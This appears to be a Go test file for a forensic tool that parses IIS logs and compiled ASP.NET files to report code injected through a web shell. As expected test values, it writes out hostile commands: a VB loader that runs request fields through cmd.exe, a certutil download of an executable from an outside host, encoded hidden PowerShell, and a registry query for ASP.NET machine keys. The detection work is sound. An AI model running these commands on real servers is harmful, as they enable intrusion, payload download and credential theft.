package command

import (
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/evidencetest"
	"github.com/get-sybers/slopmop/internal/trace"
)

// Each code the requests of a log inject is one row of the findings: what it
// starts, the fields of the request it reads, who sent it, the pages it
// names and the files that hold it. The report lists them in the order of time.
func TestInjectedCodeIsListed(t *testing.T) {
	readout, saved := report(t, evidencetest.Copy(t, "nemesiis"), "summary", "findings")
	var injected []map[string]any
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		if row["requests"] != nil {
			injected = append(injected, row)
		} else if row["code"] != nil {
			t.Errorf("%v: a row that is no injected code holds the code %v", row["finding"], row["code"])
		}
	}
	// The saved findings stand most severe first; the trace is read in the order of time.
	sort.SliceStable(injected, func(i, j int) bool {
		return fmt.Sprint(injected[i]["first"]) < fmt.Sprint(injected[j]["first"])
	})
	const page = "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_0123456789abcdef/default.aspx"
	const loader = `Dim c=HttpContext.Current.Request.Form("c"); CreateObject("WScript.Shell").Run("cmd.exe "&Chr(47)&"c "&c&" "&Chr(62)&` +
		`" C:\Windows\TEMP\o_k3x9qa.txt 2"&Chr(62)&Chr(38)&"1",0,True)`
	for _, tt := range []struct {
		row  int
		want map[string]any
	}{
		// A marker alone starts nothing.
		{0, map[string]any{
			"finding": "NemesIIS", "severity": "medium", "requests": 4.0, "refused": 1.0, "tactic": nil, "ip": "198.51.100.23", "command": nil,
			"first": "2026-12-09T14:02:10Z", "last": "2026-12-09T14:02:12Z", "files": "httperr1.log, u_ex261209.log",
		}},
		{2, map[string]any{
			"requests": 4.0, "refused": 2.0, "ip": "203.0.113.77", "command": "whoami.exe, hostname.exe", "tactic": "Discovery, Execution",
			"code": `Diagnostics.Process.Start("whoami.exe"); Diagnostics.Process.Start("hostname.exe")`,
		}},
		// A command line the code builds is read as built; what it takes from the request stands as a field.
		{3, map[string]any{
			"requests": 1.0, "code": loader, "command": `cmd.exe /c {field:c} > C:\Windows\TEMP\o_k3x9qa.txt 2>&1, field c`,
			"files": "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb, App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll, default.aspx.cdcab7d2.compiled, u_ex261209.log",
			"first": "2026-12-09T14:21:07Z", "last": "2026-12-09T14:21:08Z", "tactic": "Discovery, Execution",
		}},
		{7, map[string]any{"severity": "high", "tactic": "CredentialAccess", "command": nil, "file": page}},
		{8, map[string]any{
			"severity": "high", "tactic": "CredentialAccess, Discovery, Execution",
			"command": `cmd.exe /c reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s`,
		}},
		{9, map[string]any{"severity": "high", "command": `cmd.exe /c certutil -urlcache -split -f http://198.51.100.200:8008/gp.exe C:\Windows\Temp\gp.exe`}},
		// A command line that comes whole from a header is in no log: the header is named.
		{11, map[string]any{"requests": 3.0, "command": "header X-Cmd", "tactic": "Execution"}},
		{12, map[string]any{"command": "powershell.exe -nop -w hidden -enc dwBoAG8AYQBtAGkAIAAvAHAAcgBpAHYA, whoami /priv"}},
		// Code HTTP.sys refused each time started nothing: it has no tactic and is low.
		{13, map[string]any{
			"requests": 1.0, "refused": 1.0, "severity": "low", "tactic": nil, "attack": nil, "files": "httperr1.log",
			"command": "cmd.exe /c net localgroup administrators",
		}},
		{14, map[string]any{"ip": "203.0.113.9", "command": "cmd.exe /c echo artex-7421"}},
		// A request a worker process abandoned is one the server read.
		{18, map[string]any{
			"requests": 1.0, "refused": 0.0, "severity": "medium", "tactic": "Discovery, Execution", "files": "httperr1.log",
			"command": "cmd.exe /c taskkill /f /im w3wp.exe",
		}},
	} {
		if tt.row >= len(injected) {
			t.Fatalf("the findings hold %d rows of injected code, want more than %d", len(injected), tt.row)
		}
		for key, want := range tt.want {
			if got := injected[tt.row][key]; fmt.Sprint(got) != fmt.Sprint(want) {
				t.Errorf("row %d: %s = %v, want %v", tt.row, key, got, want)
			}
		}
	}
	if len(injected) != 19 {
		t.Errorf("the findings hold %d rows of injected code, want 19", len(injected))
	}
	// The row of the code a compiled page holds names the file a command wrote, beside the page.
	if got, _ := injected[3]["file"].(string); !strings.Contains(got, page) || !strings.HasSuffix(got, ", o_k3x9qa.txt") {
		t.Errorf("the files the code names = %q, want the page and the file its command wrote", got)
	}
	for _, want := range []string{
		"  injected    19  codes, in 28 requests of web-server logs, 4 of them refused by HTTP.sys\n",
		"\n  injected\n    [!] NemesIIS  4 requests  2026-12-09T14:02:10Z to 2026-12-09T14:02:12Z\n",
		"        refused    2 of 4 requests, by HTTP.sys before the server read them: URL\n" +
			"        runs       whoami.exe\n                   hostname.exe\n        sent by    203.0.113.77\n",
		"    [i] NemesIIS  1 request   2026-12-09T14:31:40Z\n",
		"        refused    1 of 1 request, by HTTP.sys before the server read them: BadRequest\n",
		"        runs       cmd.exe /c {field:c} > C:\\Windows\\TEMP\\o_k3x9qa.txt 2>&1\n        reads      field c\n",
		"        held in    App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb\n                   App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll\n                   default.aspx.cdcab7d2.compiled\n        wrote      o_k3x9qa.txt\n" +
			"        read back  2026-12-09T14:21:09Z 203.0.113.77 GET 200 /:\",1); #If P=0; End Sub; Shared Sub New; Dim r=HttpContext.Current.Response; r.Write(IO.File.ReadAllText(",
		"        fed by     header X-Cmd\n        reads      header X-Cmd\n",
	} {
		if !strings.Contains(readout, want) {
			t.Errorf("the report lacks %q:\n%s", want, readout)
		}
	}
}

// A file that holds injected code no request of a log carries is a row of
// its own, shown by the file at the time of the file.
func TestInjectedCodeOfAFileAlone(t *testing.T) {
	folder := evidencetest.Copy(t, "nemesiis")
	for _, log := range []string{"u_ex261209.log", "httperr1.log"} {
		if err := os.Remove(filepath.Join(folder, log)); err != nil {
			t.Fatal(err)
		}
	}
	readout, saved := report(t, folder, "findings")
	var found []map[string]any
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		if row["requests"] != nil {
			found = append(found, row)
		}
	}
	if len(found) != 1 || found[0]["requests"] != 0.0 || found[0]["first"] != "2026-12-09T14:21:07Z" ||
		found[0]["files"] != "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb, App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll, default.aspx.cdcab7d2.compiled" ||
		found[0]["command"] != `cmd.exe /c {field:c} > C:\Windows\TEMP\o_k3x9qa.txt 2>&1, field c` {
		t.Errorf("the rows of injected code = %v, want one, of the three files", found)
	}
	if want := "    [!] NemesIIS  3 files  2026-12-09T14:21:07Z to 2026-12-09T14:21:08Z  Discovery, Execution"; !strings.Contains(readout, want) {
		t.Errorf("the report lacks %q:\n%s", want, readout)
	}
}

// A log whose requests inject more different codes than a log keeps is
// named after the output is written, with how many requests are not listed.
func TestDroppedError(t *testing.T) {
	log := func(path string, dropped int) trace.Step {
		return trace.Step{File: evidence.File{Path: path}, Dropped: dropped}
	}
	for _, tt := range []struct {
		name  string
		steps []trace.Step
		want  string
	}{
		{"no log", nil, ""},
		{"a log within the limit", []trace.Step{log("a.log", 0)}, ""},
		{"two logs past it", []trace.Step{log("a.log", 3), log("b.log", 0), log("c.log", 1)},
			"2 log(s) inject more than 4096 different codes, and the requests past them are not listed: a.log: 3, c.log: 1"},
	} {
		err := droppedError(tt.steps, trace.MaxInjections)
		if got := fmt.Sprint(err); (err == nil) != (tt.want == "") || err != nil && got != tt.want {
			t.Errorf("%s: droppedError = %v, want %q", tt.name, err, tt.want)
		}
	}
}
